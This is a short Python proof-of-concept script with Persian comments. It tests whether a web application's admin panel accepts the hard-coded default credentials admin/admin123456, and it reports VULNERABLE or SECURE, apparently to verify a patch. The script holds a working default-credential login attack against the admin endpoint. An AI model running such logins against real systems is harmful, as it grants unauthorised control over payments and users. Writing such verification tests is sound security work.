"""
PoC #4 — دسترسی ادمین با اعتبارنامه‌ی پیش‌فرض
==============================================
باگ: اگر متغیر محیطی ADMIN_PASSWORD تنظیم نشود، ادمین با رمز پیش‌فرض
     `admin123456` ساخته می‌شود (config.py).
نتیجه: هر کسی که رمز پیش‌فرض را بداند، به کل پنل مدیریت (صادرکردن سکه، ban،
       تأیید پرداخت و…) دسترسی کامل پیدا می‌کند.

امید: نسخه‌ی قدیمی (بدون env) -> VULNERABLE
      نسخه‌ی پچ‌شده -> برنامه بدون تعیین رمز ادمین اصلاً بالا نمی‌آید / یا رمز قوی می‌طلبد.
"""
from config import BASE_URL, login, ADMIN
import requests


def main():
    s = requests.Session()
    # تلاش برای ورود با رمز پیش‌فرض پروژه
    from config import get_csrf
    token = get_csrf(s.get(f"{BASE_URL}/auth/login").text)
    r = s.post(f"{BASE_URL}/auth/login", data={
        "csrf_token": token,
        "username": "admin",
        "password": "admin123456",
    }, allow_redirects=True)

    # بررسی دسترسی به پنل ادمین
    panel = s.get(f"{BASE_URL}/admin/", allow_redirects=False)
    if panel.status_code == 200:
        print("[VULNERABLE] با رمز پیش‌فرض admin/admin123456 وارد پنل ادمین شدیم!")
        print("             دسترسی کامل: صدور سکه، ban کاربران، تأیید پرداخت‌ها.")
    else:
        print("[SECURE] ورود با رمز پیش‌فرض ممکن نبود (status=%s)." % panel.status_code)


if __name__ == "__main__":
    main()
